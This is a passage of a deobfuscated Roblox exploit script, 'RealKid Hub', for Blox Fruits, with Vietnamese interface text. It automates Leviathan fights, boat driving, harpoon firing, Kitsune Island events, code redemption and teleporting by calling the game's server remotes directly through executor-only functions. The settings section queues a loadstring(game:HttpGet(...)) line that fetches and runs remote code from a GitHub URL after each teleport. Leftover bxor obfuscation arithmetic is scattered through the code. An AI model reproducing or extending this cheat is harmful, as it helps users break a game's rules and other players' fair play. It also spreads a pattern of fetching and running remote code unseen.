										v100 = v97
										v97 = v98
									else
										local metatable = getmetatable(v97)
										local v101 = type(metatable) == "table" and rawget(metatable, "__iter")

										if v101 then
											v100, v97, v99 = v101(v97)
										else
											v100 = next
											v99 = nil
										end
									end

									while true do
										local v101
										v99, v101 = v100(v97, v99)

										if v99 == nil then
											for _, child in pairs(seaBeasts:GetChildren()) do
												if
													child.Name == "Leviathan Tail"
													and child:GetAttribute("HealthEnabled")
													and fn2(child)
												then
													return child
												end
											end

											for _, child in pairs(seaBeasts:GetChildren()) do
												if
													child.Name == "Leviathan"
													and not child:GetAttribute("Armored")
													and fn2(child)
												then
													return child
												end
											end

											total += v96

											if not (total <= v95) then
												return nil
											end

											if total == 2 then
												for _, child in pairs(seaBeasts:GetChildren()) do
													if not ((child.Name == "Leviathan Segment" or child.Name == "Leviathan Tail" or child.Name == "Leviathan") and child:FindFirstChild("Tinhdamage")) then
														continue
													end

													child.Tinhdamage.Value = 0
												end
											end

											local v102
											v97, v102, v99 = ipairs({ 2, 3, 4 })

											if type(v97) == "function" then
												v100 = v97
												v97 = v102
											else
												local metatable = getmetatable(v97)
												local v103 = type(metatable) == "table" and rawget(metatable, "__iter")

												if v103 then
													v100, v97, v99 = v103(v97)
												else
													v100 = next
													v99 = nil
												end
											end
										else
											for _, child in pairs(seaBeasts:GetChildren()) do
												if
													child.Name == "Leviathan Segment"
													and child:GetAttribute("SegmentId") == v101
													and fn2(child)
												then
													return child
												end
											end
										end
									end
								else
									for _, v95 in ipairs({ 2, 3, 4 }) do
										for _, child in pairs(seaBeasts:GetChildren()) do
											if
												child.Name == "Leviathan Segment"
												and child:GetAttribute("SegmentId") == v95
												and fn2(child)
											then
												return child
											end
										end
									end

									for _, child in pairs(seaBeasts:GetChildren()) do
										if
											child.Name == "Leviathan Tail"
											and child:GetAttribute("HealthEnabled")
											and fn2(child)
										then
											return child
										end
									end

									for _, child in pairs(seaBeasts:GetChildren()) do
										if
											child.Name == "Leviathan"
											and not child:GetAttribute("Armored")
											and fn2(child)
										then
											return child
										end
									end

									return nil
								end
							end

							while true do
								task.wait()
								local parent = fn()

								if not parent then
									break
								end

								v357 = parent
								local humanoid = plr.Character and plr.Character:FindFirstChildOfClass("Humanoid")

								if humanoid and humanoid.Sit then
									humanoid.Sit = false
									humanoid.Jump = true
								end

								if _G.AttackMultiSegmentsLeviathan then
									local v96 = v359()
									local tinhdamage = parent:FindFirstChild("Tinhdamage")

									if not tinhdamage then
										tinhdamage = Instance.new("IntValue")
										tinhdamage.Name = "Tinhdamage"
										tinhdamage.Parent = parent
									end

									if v96 and v96 > 0 then
										tinhdamage.Value += v96
									end
								end

								local position = parent.HumanoidRootPart.Position
								local waterBasePlane = workspace.Map:FindFirstChild("WaterBase-Plane")
								local y = waterBasePlane and waterBasePlane.Position.Y or 0

								if _G.FarmM1FruitSea or _G.FarmM1Gun then
									_tp(CFrame.new(position.X, y + 120, position.Z))
									weaponSc(_G.FarmM1FruitSea and "Blox Fruit" or "Gun")
								else
									_tp(CFrame.new(position.X, y + 180, position.Z))

									if plr:DistanceFromCharacter(position) <= 400 then
										local v96 = 1e999
										local v97

										for _, part in pairs(parent:GetChildren()) do
											if not (part.Name:find("Hitbox") and part:IsA("BasePart")) then
												continue
											end

											local distanceFromCharacter = plr:DistanceFromCharacter(part.Position)

											if not (distanceFromCharacter < v96) then
												continue
											end

											v97 = part
											v96 = distanceFromCharacter
										end

										local getgenv = getgenv()
										getgenv.Mousepos = CFrame.new(v97 and v97.Position or position)
										v349()
									end
								end

								if not _G.Leviathan1 then
									return
								end
							end

							v357 = nil
						end)
					end
				end)
				Players:AddToggle({
					FarmFlags = { "AutoFireShootHeartLeviathan" },
					Name = "Auto Shoot Leviathan Heart",
					Description = "Tự đưa Beast Hunter vào vị trí và bắn Frozen Heart",
					Default = false,
					Flag = "AutoFireShootHeartLeviathan",
					Callback = function(autoFireShootHeartLeviathan)
						_G.AutoFireShootHeartLeviathan = autoFireShootHeartLeviathan
					end,
				})
				Players:AddToggle({
					Name = "Wait for Ice Before Shooting Heart",
					Description = "Chờ băng tan rồi bắn tim levithan",
					Default = false,
					Flag = "WaitForHeartIce",
					Callback = function(waitForHeartIce)
						_G.WaitForHeartIce = waitForHeartIce
					end,
				})
				local v360 = {}
				v360.Hydra = {
					Vector3.new(7415.83251953125, 24.0008487701416, -6664.6826171875),
					Vector3.new(1162.8353271484375, 24.00018882751465, -1825.8121337890625),
					Vector3.new(2517.887451171875, 24.000118255615234, 5109.43115234375),
					Vector3.new(5172.72607421875, 23.999813079833984, 3893.62451171875),
					(Vector3.new(5203.80908203125, 24.001039505004883, 2013.0904541015625)),
				}
				v360.Tiki = {
					Vector3.new(7415.83251953125, 24.0008487701416, -6664.6826171875),
					Vector3.new(-4703.16015625, 24.000019073486328, -7.822202682495117),
					Vector3.new(-8762.3310546875, 23.99974822998047, -452.2586669921875),
					Vector3.new(-15018.0634765625, 23.999053955078125, 199.0315399169922),
					(Vector3.new(-8225653 / 512, 23.9991512298584, 421.8982238769531)),
				}
				local v361 = bit32.bxor(v3, 541746318)

				local function v362(instance, list, fn)
					local vehicleSeat = instance:FindFirstChildWhichIsA("VehicleSeat")
					local primaryPart = instance.PrimaryPart

					if not (vehicleSeat and primaryPart) then
						return
					end

					if v361 == 209642523 then
						local v97 = v361
						v361 = bit32.bxor(v97, 1518395607)
					end

					local v97 = 1e999
					local v98 = 1

					for i, item in ipairs(list) do
						local magnitude = (item - primaryPart.Position).Magnitude

						if not (magnitude < v97) then
							continue
						end

						v98 = i
						v97 = magnitude
					end

					local count = #list
					local v99 = 1
					local v100 = v98 + 0 - v99 + v99

					if not (v100 <= count) then
						return
					end

					local v101 = list[v100]

					while true do
						if fn() and instance.Parent and primaryPart.Parent and plr.Character.Humanoid.Sit then
							if v141() then
								vehicleSeat.ThrottleFloat = 0
								vehicleSeat.Throttle = 0
								break
							elseif (v101 - primaryPart.Position).Magnitude < 10 then
								vehicleSeat.ThrottleFloat = 0
								vehicleSeat.Throttle = 0
							else
								local vector3 = Vector3.new(v101.X, primaryPart.Position.Y, v101.Z)
								local v102 = primaryPart.CFrame.LookVector * Vector3.new(1, 0, 1)
								local unit = (vector3 - primaryPart.Position).Unit

								if math.deg(math.acos(math.clamp(v102.Unit:Dot(unit), -1, 1))) <= 5 then
									vehicleSeat.ThrottleFloat = 1
									vehicleSeat.Throttle = 1
								else
									instance:SetPrimaryPartCFrame(CFrame.lookAt(primaryPart.Position, vector3))
									vehicleSeat.ThrottleFloat = 0
									vehicleSeat.Throttle = 0
								end

								task.wait()
								continue
							end
						end

						if not fn() then
							return
						end

						if not plr.Character.Humanoid.Sit then
							break
						end

						v100 += v99

						if v100 <= count then
							v101 = list[v100]
						else
							break
						end
					end
				end

				Players:AddToggle({
					FarmFlags = { "SailBoat_Hydra" },
					Name = "Auto Drive To Hydra Island",
					Description = "Lái Thuyền Về Hydra Island( Không nên đi xuyên địa hình vì có thể bị kẹt)",
					Default = false,
					Flag = "AutoDriveToHydraIsland",
					Callback = function(sailBoat_Hydra)
						_G.SailBoat_Hydra = sailBoat_Hydra
					end,
				})
				callback2 = task
				callback3 = bit32.bxor(v3, 540010313)
				v179 = v361
				v361 = bit32.bxor(v179, callback3)
				callback2.spawn(function()
					while task.wait(Sec) do
						if not _G.SailBoat_Hydra or v141() then
							continue
						end

						pcall(function()
							local v98 = CheckBoat()

							if not v98 then
								TryBuySelectedBoat()
							elseif
								plr.Character.Humanoid.Sit
								and plr.Character.Humanoid.SeatPart ~= v98.VehicleSeat
							then
								local humanoid = plr.Character.Humanoid
								local humanoid2 = plr.Character.Humanoid
								humanoid.Sit = false
								humanoid2.Jump = true
							elseif plr.Character.Humanoid.Sit == false then
								local v99 = v98.VehicleSeat.CFrame * CFrame.new(0, 1, 0)
								_tp(v99, "seat")
							else
								v362(v98, v360.Hydra, function()
									return _G.SailBoat_Hydra
								end)

								repeat
									task.wait(Sec)
									local sailBoat_Hydra = _G.SailBoat_Hydra
									local v99

									if sailBoat_Hydra then
										v99 = not plr.Character:WaitForChild("Humanoid").Sit
									else
										v99 = not sailBoat_Hydra
									end
								until v99
							end
						end)
					end
				end)
				Players:AddToggle({
					FarmFlags = { "SailBoat_Tiki" },
					Name = "Auto Drive To Tiki Outport",
					Description = "Lái Thuyền Về Tiki Outport ( Không nên đi xuyên địa hình vì có thể bị kẹt)",
					Default = false,
					Flag = "AutoDriveToTikiOutport",
					Callback = function(sailBoat_Tiki)
						_G.SailBoat_Tiki = sailBoat_Tiki
					end,
				})
				task.spawn(function()
					while task.wait(Sec) do
						if not _G.SailBoat_Tiki or v141() then
							continue
						end

						pcall(function()
							local v98 = CheckBoat()

							if not v98 then
								TryBuySelectedBoat()
							elseif
								plr.Character.Humanoid.Sit
								and plr.Character.Humanoid.SeatPart ~= v98.VehicleSeat
							then
								local humanoid = plr.Character.Humanoid
								local humanoid2 = plr.Character.Humanoid
								humanoid.Sit = false
								humanoid2.Jump = true
							elseif plr.Character.Humanoid.Sit == false then
								local v99 = v98.VehicleSeat.CFrame * CFrame.new(0, 1, 0)
								_tp(v99, "seat")
							else
								v362(v98, v360.Tiki, function()
									return _G.SailBoat_Tiki
								end)

								repeat
									task.wait(Sec)
									local sailBoat_Tiki = _G.SailBoat_Tiki
									local v99

									if sailBoat_Tiki then
										v99 = not plr.Character:WaitForChild("Humanoid").Sit
									else
										v99 = not sailBoat_Tiki
									end
								until v99
							end
						end)
					end
				end)
				local v363
				local v364 = bit32.bxor(v3, 843138583)

				local function v365(bodyGyro, p, fn)
					if v363 and v363.Gyro == bodyGyro then
						local v100 = v363
						v100.Target = p
						v100.IsActive = fn
					else
						if v363 then
							v363.Changed:Disconnect()
							v363.Check:Disconnect()
							v363 = nil
						end

						if not bodyGyro then
							return
						end

						local v100 = {}
						v100.Gyro = bodyGyro
						v100.Target = p
						v100.IsActive = fn

						local function fn2()
							v100.Changed:Disconnect()
							v100.Check:Disconnect()

							if v363 ~= v100 then
								return
							end

							v363 = nil
						end

						v100.Changed = bodyGyro:GetPropertyChangedSignal("CFrame"):Connect(function()
							if not bodyGyro.Parent then
								fn2()
							elseif v100.IsActive() then
								if not ((bodyGyro.CFrame.LookVector - v100.Target.LookVector).Magnitude > 0.0001) then
									return
								end

								bodyGyro.CFrame = v100.Target
							else
								fn2()
							end
						end)
						local RunService = game:GetService("RunService")
						v100.Check = RunService.Heartbeat:Connect(function()
							if not bodyGyro.Parent then
								fn2()
							elseif not v100.IsActive() then
								fn2()
							end
						end)

						if v364 == 459730784 then
							local v101 = v364
							v364 = bit32.bxor(v101, 332982759)
							v363 = v100
							bodyGyro.CFrame = p
						else
							v363 = v100
							bodyGyro.CFrame = p
						end
					end
				end

				callback2 = bit32.bxor(v3, 1070171238)
				callback3 = v364
				v364 = bit32.bxor(callback3, callback2)

				local function v366()
					if v141() then
						return
					end

					local frozenHeart = workspace.Map:FindFirstChild("FrozenHeart")
					local inside = frozenHeart and frozenHeart:FindFirstChild("Inside")
					local cube = frozenHeart and frozenHeart:FindFirstChild("Cube")

					if not (inside and cube) then
						return
					end

					if inside:GetAttribute("Harpooned") then
						return
					end

					local v101 = CheckBoat()
					local vehicleSeat = v101 and v101:FindFirstChildWhichIsA("VehicleSeat")
					local harpoon = v101 and v101:FindFirstChild("Harpoon")
					local seat = harpoon and harpoon:FindFirstChild("Seat")
					local humanoid = plr.Character and plr.Character:FindFirstChildOfClass("Humanoid")

					if not v101 then
						return
					end

					if not (vehicleSeat and harpoon and seat) then
						return
					end

					if not humanoid then
						return
					end

					local v102 = (seat.Position - vehicleSeat.Position) * Vector3.new(1, 0, 1)
					local v103 = not (v102.Magnitude > 0) and 0 or math.atan2(v102.X, -v102.Z)
					local cframe = CFrame.Angles(0, v103, 0)
					local v104 = Vector3.new(
						cube.Position.X - seat.Position.X,
						0,
						cube.Position.Z + 227 - seat.Position.Z
					) + v102 - cframe:VectorToWorldSpace(v102)
					local cframe2 = CFrame.new(vehicleSeat.Position + v104) * cframe * vehicleSeat.CFrame.Rotation
					local character = plr.Character
					v365(vehicleSeat:FindFirstChildOfClass("BodyGyro"), cframe2, function()
						local autoFireShootHeartLeviathan = _G.AutoFireShootHeartLeviathan

						if not autoFireShootHeartLeviathan then
							return autoFireShootHeartLeviathan
						end

						local v106 = v141()

						if not v106 then
							local selected = v101.Parent ~= nil

							if not selected then
								return selected
							end

							local selected2 = vehicleSeat.Parent ~= nil

							if not selected2 then
								return selected2
							end

							local selected3 = frozenHeart.Parent == workspace.Map

							if not selected3 then
								return selected3
							end

							local selected4 = inside.Parent == frozenHeart

							if not selected4 then
								return selected4
							end

							local harpooned = inside:GetAttribute("Harpooned")

							if not harpooned then
								local selected5 = character == plr.Character

								if not selected5 then
									return selected5
								end

								return humanoid.Health > 0
							end

							return not harpooned
						end

						return not v106
					end)

					if v104.Magnitude > 5 or math.abs(v103) > 0.017453292519943295 then
						if humanoid.SeatPart == vehicleSeat then
							local tween = TW:Create(
								vehicleSeat,
								TweenInfo.new(
									math.max(v104.Magnitude / vehicleSeat.MaxSpeed, 0.1),
									Enum.EasingStyle.Quad
								),
								{ CFrame = cframe2 }
							)
							tween:Play()
							tween.Completed:Wait()
						elseif humanoid.Sit then
							humanoid.Sit = false
							humanoid.Jump = true
						else
							_tp(vehicleSeat.CFrame, "seat")
						end
					elseif humanoid.SeatPart == seat then
						if not _G.WaitForHeartIce then
							replicated.Remotes.CommF_:InvokeServer(
								"FireHarpoon",
								0.6108652381980153,
								0.00044342573293783646,
								harpoon,
								workspace:GetServerTimeNow()
							)
						elseif not workspace.Map:FindFirstChild("IceSpike", true) then
							replicated.Remotes.CommF_:InvokeServer(
								"FireHarpoon",
								0.6108652381980153,
								0.00044342573293783646,
								harpoon,
								workspace:GetServerTimeNow()
							)
						end
					elseif humanoid.Sit then
						humanoid.Sit = false
						humanoid.Jump = true
					else
						_tp(seat.CFrame, "seat")
					end
				end

				task.spawn(function()
					while task.wait(Sec) do
						if _G.AutoFireShootHeartLeviathan then
							pcall(v366)
						end
					end
				end)
				Players:AddToggle({
					FarmFlags = { "AutoHydraLantern" },
					Name = "Auto Ignite Hydra Lanterns (Draco V4)",
					Description = "Tự thắp đèn Hydra để mở khóa Draco V4",
					Default = false,
					Flag = "AutoHydraLantern",
					Callback = function(autoHydraLantern)
						_G.AutoHydraLantern = autoHydraLantern

						if not autoHydraLantern then
							v139 = 1
						end
					end,
				})
				local v367 = {
					CFrame.new(5579.53125, 1208.20996, 906.776611),
					CFrame.new(5626.26904, 1208.25122, 899.946533),
					CFrame.new(5602.60791, 1212.59827, 870.156433),
				}
				task.spawn(function()
					while task.wait(0.25) do
						pcall(function()
							if not v141() then
								return
							end

							local character = plr.Character
							local humanoid = character and character:FindFirstChildOfClass("Humanoid")
							local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")

							if not (humanoidRootPart and humanoid) then
								return
							end

							if humanoid.Health <= 0 then
								return
							end

							local v102 = v138
							local v103 = v139

							if humanoid.Sit or humanoid.SeatPart then
								local seatPart = humanoid.SeatPart

								if seatPart and seatPart:IsA("VehicleSeat") then
									seatPart.ThrottleFloat = 0
									seatPart.Throttle = 0
								end

								if v18 then
									v18:Cancel()
									v18 = nil
								end

								v148()
								humanoid.Sit = false
								humanoid.Jump = true
							else
								if v103 <= 3 then
									local v104 = v367[v103]

									if (humanoidRootPart.Position - v104.Position).Magnitude > 8 then
										_tp(v104)
										return
									end

									local v105 = 15
									local v106

									for _, proximityPrompt in ipairs(workspace:GetDescendants()) do
										if not (proximityPrompt:IsA("ProximityPrompt") and proximityPrompt.Enabled) then
											continue
										end

										local parent = proximityPrompt.Parent
										local worldPosition = parent
											and (parent:IsA("Attachment") and parent.WorldPosition or parent:IsA("BasePart") and parent.Position or parent:IsA("Model") and parent:GetPivot().Position)

										if not worldPosition then
											continue
										end

										local magnitude = (worldPosition - v104.Position).Magnitude

										if not (magnitude < v105 and (worldPosition - humanoidRootPart.Position).Magnitude <= proximityPrompt.MaxActivationDistance) then
											continue
										end

										v106 = proximityPrompt
										v105 = magnitude
									end

									if v106 then
										fireproximityprompt(v106, v106.HoldDuration)
									end

									task.wait(0.5)
								else
									local hydraIslandClient = workspace:FindFirstChild("HydraIslandClient")
									local remoteFunction = hydraIslandClient
										and hydraIslandClient:FindFirstChild("RemoteFunction")

									if not remoteFunction then
										return
									end

									remoteFunction:InvokeServer("Interacted")
								end

								if not v141() then
									return
								end

								if v102 ~= v138 then
									return
								end

								if v103 ~= v139 then
									return
								end

								if plr.Character ~= character then
									return
								end

								if not (humanoid.Health > 0) then
									return
								end

								v139 = v103 + 1
							end
						end)
					end
				end)
				Players:AddSection("Kitsune Island / Event")
				callback2 = bit32.bxor(v77, v3)
				local v368 = Players:AddParagraph("Kitsune Island Status", "")
				task.spawn(function()
					while task.wait(0.2) do
						if workspace.Map:FindFirstChild("KitsuneIsland") then
							v368:SetDesc("Kitsune Island : True")
						else
							local setDesc, v103, v104

							if workspace._WorldOrigin.Locations:FindFirstChild("Kitsune Island") then
								setDesc = v368.SetDesc
								v103 = v368
								v104 = "Kitsune Island : True"
							else
								setDesc = v368.SetDesc
								v103 = v368
								v104 = "Kitsune Island : False"
							end

							setDesc(v103, v104)
						end
					end
				end)
				Players:AddToggle({
					FarmFlags = { "AutofindKitIs" },
					Name = "Auto Find Kitsune Island",
					Description = "Tự động tìm đảo và vào đảo",
					Default = false,
					Flag = "AutoFindKitsuneIsland",
					Callback = function(autofindKitIs)
						_G.AutofindKitIs = autofindKitIs
					end,
				})
				task.spawn(function()
					while task.wait(Sec) do
						if _G.AutofindKitIs then
							pcall(function()
								if workspace._WorldOrigin.Locations:FindFirstChild("Kitsune Island", true) then
									_tp(workspace._WorldOrigin.Locations:FindFirstChild("Kitsune Island").CFrame)
									return
								end

								local v103 = CheckBoat()

								if not v103 then
									TryBuySelectedBoat()
								elseif plr.Character.Humanoid.Sit == false then
									local v104 = v103.VehicleSeat.CFrame * CFrame.new(0, 1, 0)
									_tp(v104, "seat")
								else
									local cframe = CFrame.new(-10000000, 31, 37016.25)

									repeat
										task.wait()
										local v104 = CheckEnemiesBoat()
											or CheckTerrorShark()
											or CheckPirateGrandBrigade()
										_tp(CFrame.new(-10000000, GetStableBoatHeight(31, 150, v104), 37016.25), "boat")
									until
										not _G.AutofindKitIs
										or (cframe.Position - plr.Character.HumanoidRootPart.Position).Magnitude <= 10
										or workspace._WorldOrigin.Locations:FindFirstChild("Kitsune Island")
										or plr.Character.Humanoid.Sit == false

									plr.Character.Humanoid.Sit = false
								end
							end)
						end
					end
				end)
				Players:AddToggle({
					FarmFlags = { "tweenShrine" },
					Name = "Auto Teleport to Shrine Actived",
					Description = "Bay Đến đảo",
					Default = false,
					Flag = "AutoTeleportToShrineActived",
					Callback = function(tweenShrine)
						_G.tweenShrine = tweenShrine
					end,
				})
				task.spawn(function()
					while task.wait(0.1) do
						if _G.tweenShrine then
							pcall(function()
								local kitsuneIsland = workspace.Map:FindFirstChild("KitsuneIsland")
								local shrineActive = kitsuneIsland and kitsuneIsland:FindFirstChild("ShrineActive")
								local pivot = shrineActive and shrineActive:GetPivot()
								local v103 = v15()

								if pivot and v103 then
									if (v103.Position - pivot.Position).Magnitude > 10 then
										_tp(pivot)
									else
										local reTouchKitsuneStatue = replicated.Modules.Net:FindFirstChild("RE/TouchKitsuneStatue")

										if not reTouchKitsuneStatue then
											return
										end

										reTouchKitsuneStatue:FireServer()
										task.wait(5)
									end
								else
									local kitsuneIsland2 = workspace._WorldOrigin.Locations:FindFirstChild("Kitsune Island")

									if not kitsuneIsland2 then
										return
									end

									_tp(kitsuneIsland2.CFrame * CFrame.new(0, 500, 0))
								end
							end)
						end
					end
				end)
				Players:AddToggle({
					FarmFlags = { "Collect_Ember" },
					Name = "Auto Collect Azure Ember",
					Description = "Auto Nhặt",
					Default = false,
					Flag = "AutoCollectAzureEmber",
					Callback = function(collect_Ember)
						_G.Collect_Ember = collect_Ember
					end,
				})
				task.spawn(function()
					while task.wait(0.1) do
						if _G.Collect_Ember then
							pcall(function()
								if
									workspace:WaitForChild("AttachedAzureEmber")
									or workspace:WaitForChild("EmberTemplate")
								then
									notween(workspace:WaitForChild("EmberTemplate"):FindFirstChild("Part").CFrame)
								else
									_tp(workspace._WorldOrigin.Locations:FindFirstChild("Kitsune Island").CFrame * CFrame.new(0, 500, 0))
									replicated.Modules.Net["RF/KitsuneStatuePray"]:InvokeServer()
								end
							end)
						end
					end
				end)
				local v369 = bit32.bxor(callback2, 884310154)

				callback3 = function(azureEmberToTrade)
					_G.AzureEmberToTrade = azureEmberToTrade

					if v369 + 388304031 ~= 277552756 then
						return
					end

					local v104 = v369
					v369 = bit32.bxor(v104, 3221048749)
				end

				v179 = (callback2 + 3761696634) % 4294967296
				local v370 = v369
				v369 = bit32.bxor(v370, v179)
				Players:AddSlider({
					Name = "Azure Ember To Trade",
					Description = "Số Azure Ember tối thiểu để đổi",
					Default = 1,
					Min = 1,
					Max = 25,
					Increase = 1,
					Flag = "AzureEmberToTrade",
					Callback = callback3,
				})
				Players:AddToggle({
					Name = "Auto Trade Azure Ember",
					Description = "Tự Động Đổi",
					Default = false,
					Flag = "AutoTradeAzureEmber",
					Callback = function(trade_Ember)
						_G.Trade_Ember = trade_Ember
					end,
				})
				task.spawn(function()
					while task.wait(Sec) do
						if _G.Trade_Ember then
							pcall(function()
								if not (GetM("Azure Ember") >= (_G.AzureEmberToTrade or 1)) then
									return
								end

								if not workspace._WorldOrigin.Locations:FindFirstChild("Kitsune Island", true) then
									return
								end

								replicated.Modules.Net:FindFirstChild("RF/KitsuneStatuePray"):InvokeServer()
							end)
						end
					end
				end)
				Players:AddButton({
					Name = "Trade Items Azure",
					Description = "Đổi vật phẩm",
					Callback = function()
						replicated.Modules.Net:FindFirstChild("RF/KitsuneStatuePray"):InvokeServer()
					end,
				})
				Players:AddButton({
					Name = "Talk with kitsune statue",
					Description = "Nói chuyện",
					Callback = function()
						replicated.Modules.Net:FindFirstChild("RE/TouchKitsuneStatue"):FireServer()
					end,
				})
				v56 = v3 + 1006808
				v77 = callback2 - 652754830
				v69 = bit32.bxor(v2, 664846232)
			end

			v3 = v32:MakeTab({ Title = "Settings", Icon = "settings" })
			v3:AddSection("Config")
			v3:AddDropdown({
				Name = "Language",
				Description = "Đổi ngôn ngữ giao diện ngay lập tức.",
				Options = { "Tiếng Việt", "English" },
				Default = "Tiếng Việt",
				Flag = "InterfaceLanguage",
				Callback = function()
					v32:RefreshLanguage()
				end,
			})
			v3:AddButton({
				Name = "Copy Config",
				Description = "Copy config. Dán vào executor trước khi chạy RealKid.",
				Callback = function()
					local formatted = ("local h=game:GetService(%q);local p=game:GetService(%q).LocalPlayer;local j=%q;if makefolder and isfolder then if not isfolder(%q) then makefolder(%q) end;if not isfolder(%q) then makefolder(%q) end end;if writefile then writefile(%q..p.Name..%q,j) end;getgenv().RealKidConfig=h:JSONDecode(j)"):format(
						"HttpService",
						"Players",
						HttpService:JSONEncode(getgenv().Flags),
						"RealKidHub",
						"RealKidHub",
						"RealKidHub/save2",
						"RealKidHub/save2",
						"RealKidHub/save2/",
						".json"
					)
					setclipboard(formatted)
					v32:Notify({
						Title = "Thành Công",
						Desc = "Đã copy config. Dán vào executor trước khi chạy RealKid.",
						Duration = 5,
					})
				end,
			})
			v3:AddButton({
				Name = "Reset Config",
				Description = "Xóa toàn bộ cài đặt đã lưu trước đó",
				Callback = function()
					local Players2 = game:GetService("Players")
					local v82 = "RealKidHub/save2" .. "/" .. Players2.LocalPlayer.Name .. ".json"

					if isfile and isfile(v82) then
						delfile(v82)
					end

					local getgenv = getgenv()
					getgenv.Flags = {}
					v32:Notify({
						Title = "Thành Công",
						Desc = "Đã xóa config! Hãy chạy lại script để áp dụng.",
						Duration = 5,
					})
				end,
			})
			v3:AddSection("Teleports & Misc")
			v3:AddToggle({
				Name = "Instant TP",
				Description = "Hoạt động với Trái Gravity 100 mastery",
				Default = false,
				Flag = "InstantTP",
				Callback = function(instantTP)
					_G.InstantTP = instantTP
				end,
			})

			local function v371()
				local map = workspace:FindFirstChild("Map")
				local circleIsland = map and map:FindFirstChild("CircleIsland")
				local lavaParts = circleIsland and circleIsland:FindFirstChild("LavaParts")

				if not lavaParts then
					return
				end

				for _, part in ipairs(lavaParts:GetChildren()) do
					if part:IsA("BasePart") then
						part:Destroy()
					end
				end
			end

			task.spawn(function()
				while task.wait(1) do
					if _G.AutoDestroyLava then
						pcall(v371)
					end
				end
			end)
			v3:AddSlider({
				Name = "Tween Speed",
				Default = 190,
				Flag = "TweenSpeedV4",
				Min = 150,
				Max = 340,
				Callback = function(p)
					local tweenSpeed = math.clamp(tonumber(p) or 190, 150, 340)
					local getgenv_2 = getgenv()
					getgenv_2.TweenSpeed = math.min(tweenSpeed, 200)

					if v18 then
						v18:Cancel()
						v18 = nil
					end

					v148()
					v20 = Vector3.new(0, 0, 0)

					if not (tweenSpeed > 200) then
						local getgenv = getgenv()
						getgenv.TweenSpeed = tweenSpeed
						return tweenSpeed
					end

					local v83

					for _, v84 in ipairs(GetInventoryByType("Accessory")) do
						if
							v84.Name == "Hunter Cape (Green)"
							or v84.Name == "Hunter Cape (Red)"
							or v84.Name == "Hunter Cape (Black)"
						then
							v83 = v84
							break
						end
					end

					if v83 then
						local realKidInventoryModules = getgenv().RealKidInventoryModules
						local success, result = pcall(function(): boolean
							if realKidInventoryModules.Service:ReadItem(
								realKidInventoryModules.Keys.IS_EQUIPPED,
								v83.ItemId,
								v83.NetworkedUID
							) ~= true then
								replicated.Remotes.CommF_:InvokeServer("LoadItem", v83.NetworkedUID or v83.Name)
							end

							local v84 = tick() + 2

							while realKidInventoryModules.Service:ReadItem(
								realKidInventoryModules.Keys.IS_EQUIPPED,
								v83.ItemId,
								v83.NetworkedUID
							) ~= true do
								if getgenv().Flags.TweenSpeedV4 ~= tweenSpeed then
									return false
								end

								task.wait(0.1)

								if v84 <= tick() then
									return false
								end
							end

							return true
						end)

						if getgenv().Flags.TweenSpeedV4 ~= tweenSpeed then
							return
						end

						if not (success and result) then
							v32:Notify({
								Title = "Tween Speed",
								Content = "Chưa trang bị được Hunter Cape. Tốc độ tối đa là 200 stud/giây.",
							})
							return 200
						end

						local getgenv = getgenv()
						getgenv.TweenSpeed = tweenSpeed
						return tweenSpeed
					end

					v32:Notify({
						Title = "Tween Speed",
						Content = "Bạn không có Hunter Cape. Tốc độ tối đa là 200 stud/giây.",
					})
					return 200
				end,
			})
			Players = {
				Name = "Auto Destroy Lava",
				Description = "Tự động xóa lava",
				Default = true,
				Flag = "auto_destroy_lava",
			}
			local v372 = v77 + 227508237

			v2 = function(autoDestroyLava)
				_G.AutoDestroyLava = autoDestroyLava

				if v372 ~= 209852385 then
					return
				end

				local v83 = v372
				v372 = bit32.bxor(v83, 2486401757)
			end

			callback2 = v372
			v372 = bit32.bxor(callback2, 233335997)
			Players.Callback = v2
			v3:AddToggle(Players)
			getgenv().UsePortalTP = true
			v3:AddToggle({
				Name = "Auto Load Script",
				Description = "Tự chạy lại sau khi teleport",
				Default = true,
				Flag = "auto_load_script",
				Callback = function(p)
					if not p then
						return
					end

					local queue_on_teleport = syn and syn.queue_on_teleport or queue_on_teleport

					if not queue_on_teleport then
						return
					end

					queue_on_teleport("repeat task.wait() until game:IsLoaded()\nloadstring(game:HttpGet(\"https://raw.githubusercontent.com/realkidhub/realkid/refs/heads/main/main.lua\"))()")
				end,
			})
			local v373 = {
				"EASTEREXP",
				"LIGHTNINGABUSE",
				"NEW",
				"1LOSTADMIN",
				"ZIOLES",
				"1BILLION",
				"3BVISITS",
				"BANEXPLOIT",
				"Sub2Fer999",
				"Enyu_is_Pro",
				"JCWK",
				"StarcodeHEO",
				"MagicBUS",
				"KittGaming",
				"SUB2CAPTAINMAUI",
				"Sub2OfficialNoobie",
				"TheGreatAce",
				"Sub2NoobMaster123",
				"Sub2Daigrock",
				"Axiore",
				"StrawHatMaine",
				"TantaiGaming",
				"Bluxxy",
				"SUB2GAMERROBOT_EXP1",
				"KITT_RESET",
				"SUB2GAMERROBOT_RESET1",
				"Sub2UncleKizaru",
				"CHANDLER",
				"Fudd10",
				"fudd10_v2",
				"Bignews",
				"2DIEMAUAKSID",
				"BINZINCHAUBU49",
				"HOMELESS",
				"EDAZIMEFIN34",
			}

			local function v374(p)
				pcall(function()
					v32:Notify({
						Title = "Bắt Đầu Nhập Code",
						Content = "Vui lòng không tắt Hub. Đang cày code...",
						Image = "rbxassetid://96220014754961",
						Duration = 3,
					})
				end)
				task.spawn(function()
					for _, v85 in ipairs(v373) do
						if p and not getgenv().Flags.AutoRedeemCodes then
							return
						end

						pcall(function()
							replicated.Remotes.Redeem:InvokeServer(v85)
						end)
						task.wait(1.5)
					end

					pcall(function()
						v32:Notify({
							Title = "Redeem Hoàn Tất!",
							Content = "Đã thử nhập toàn bộ code trong danh sách.",
							Image = "rbxassetid://96220014754961",
							Duration = 5,
						})
					end)
				end)
			end

			v3:AddButton({
				Name = "Redeem All Codes",
				Description = "Tự động nhập toàn bộ Code",
				Callback = function()
					v374()
				end,
			})
			v3:AddToggle({
				Name = "Auto Redeem All Codes",
				Description = "Tự động nhập toàn bộ Code",
				Default = false,
				Flag = "AutoRedeemCodes",
				Callback = function(p)
					if not p then
						return
					end

					v374(true)
				end,
			})
			v2 = v3.AddDropdown
			Players = {
				Name = "Choose Team",
				Description = "Chọn team khi vào game",
				Options = { "Marines", "Pirates" },
				Default = getgenv().Team or "Marines",
			}
			Players.Flag = "selected_team"

			function Players.Callback(team)
				local getgenv = getgenv()
				getgenv.Team = team
			end

			v2(v3, Players)
